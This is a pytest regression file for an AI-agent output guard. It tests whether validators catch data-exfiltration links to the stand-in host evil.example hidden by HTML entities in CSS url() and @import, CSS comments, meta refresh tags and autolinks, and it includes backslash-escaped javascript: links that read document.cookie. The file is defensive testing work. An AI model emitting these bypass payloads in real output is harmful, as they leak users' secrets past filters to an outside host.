"""Regressions for the round-7 middleware detection review: URLs read through character
references a renderer never decodes, CSS comments, meta refresh, and a backslash-escaped
scheme in a markdown destination."""

from __future__ import annotations

import pytest

from agentsec.middleware.validators import (
    BlocklistLinkValidator,
    DangerousContentValidator,
    ExfilLinkValidator,
    OutputGuard,
)
from agentsec.sandbox.blocklist import Blocklist

# A <style> element's text is never character-reference decoded, and a style attribute only
# once, so "&num;" and "&quot;" stay literal userinfo and the fetch goes to evil.example.
_CSS_ENTITY = [
    '<style>body{background:url("//ok.com&num;@evil.example/?d=SECRET")}</style>',
    '<style>@import "//ok.com&quot;@evil.example/?d=SECRET";</style>',
    "<div style=\"background:url('//ok.com&amp;num;@evil.example/?d=SECRET')\">x</div>",
]


@pytest.mark.parametrize("text", _CSS_ENTITY)
def test_css_url_entity_does_not_hide_host(text: str) -> None:
    result = OutputGuard.default(allowed_hosts=["ok.com"]).process(text)
    assert any("evil.example" in v.message for v in result.violations), result.violations
    assert "evil.example" not in result.text or not result.allowed


@pytest.mark.parametrize("text", _CSS_ENTITY)
def test_css_url_entity_does_not_pass_blocklist(text: str) -> None:
    v = BlocklistLinkValidator(Blocklist.from_entries(domains=["evil.example"]))
    assert v.check(text)


# Bare URLs and autolinks are taken literally by GFM linkify and markdown-it.
@pytest.mark.parametrize(
    "text",
    [
        "see https://ok.com&num;@evil.example/?d=SECRET",
        "<https://ok.com&num;@evil.example/?d=SECRET>",
    ],
)
def test_bare_url_entity_does_not_hide_host(text: str) -> None:
    v = ExfilLinkValidator(["ok.com"])
    found = v.check(text)
    assert found and all("evil.example" in x.message for x in found), found
    assert "evil.example" not in v.sanitize(text)
    blocklist = BlocklistLinkValidator(Blocklist.from_entries(domains=["evil.example"]))
    assert blocklist.check(text)


def test_entity_hidden_scheme_still_caught() -> None:
    # The decoded reading is still checked: "&#58;" is ":" in an attribute value.
    assert ExfilLinkValidator(["ok.com"]).check('<img src="https&#58;//evil.example/x">')


def test_plain_allowed_urls_still_pass() -> None:
    v = ExfilLinkValidator(["ok.com"])
    assert not v.check('<img src="https://ok.com/a.png?x=1&amp;y=2"> https://ok.com/?a=1&b=2')


# The CSS tokenizer drops comments, so each is a valid import of //evil.example.
@pytest.mark.parametrize(
    "text",
    [
        '<style>@import/**/"//evil.example/?d=SECRET";</style>',
        "<style>@import /* x */ '//evil.example/?d=SECRET';</style>",
        '<style>@import/*a*//*b*/"//evil.example/?d=SECRET";</style>',
    ],
)
def test_css_import_after_comment_is_fetch(text: str) -> None:
    result = OutputGuard.default().process(text)
    assert any("image" in v.message for v in result.violations), result.violations
    assert "evil.example" not in result.text


def test_unclosed_css_comments_stay_linear() -> None:
    ExfilLinkValidator().check("<style>" + "@import/*" * 20000)


@pytest.mark.parametrize(
    "text",
    [
        '<meta http-equiv="refresh" content="0;url=//evil.example/?d=SECRET">',
        '<meta http-equiv="refresh" content="0; https&#58;//evil.example/?d=SECRET">',
        "<meta http-equiv=refresh content=\"5, URL = '//evil.example/?d=SECRET'\">",
        '<meta http-equiv="refresh" content=".5 //evil.example/?d=SECRET">',
    ],
)
def test_meta_refresh_is_fetch(text: str) -> None:
    result = OutputGuard.default().process(text)
    assert any("image" in v.message for v in result.violations), result.violations
    assert "evil.example" not in result.text


def test_meta_without_refresh_value_is_ignored() -> None:
    assert not ExfilLinkValidator().check(
        '<meta name="viewport" content="width=device-width, initial-scale=1">'
    )


@pytest.mark.parametrize(
    "text",
    [
        "[click here](javascript\\:alert(document.cookie))",
        "[click][r]\n\n[r]: javascript\\:alert(1)",
        "[c](vbscript\\:msgbox(1))",
        "[c](data\\:text\\/html,<b>x</b>)",
    ],
)
def test_backslash_escaped_scheme_is_dangerous(text: str) -> None:
    v = DangerousContentValidator()
    assert v.check(text)
    assert not v.check(v.sanitize(text))
    assert not OutputGuard.default().process(text).allowed
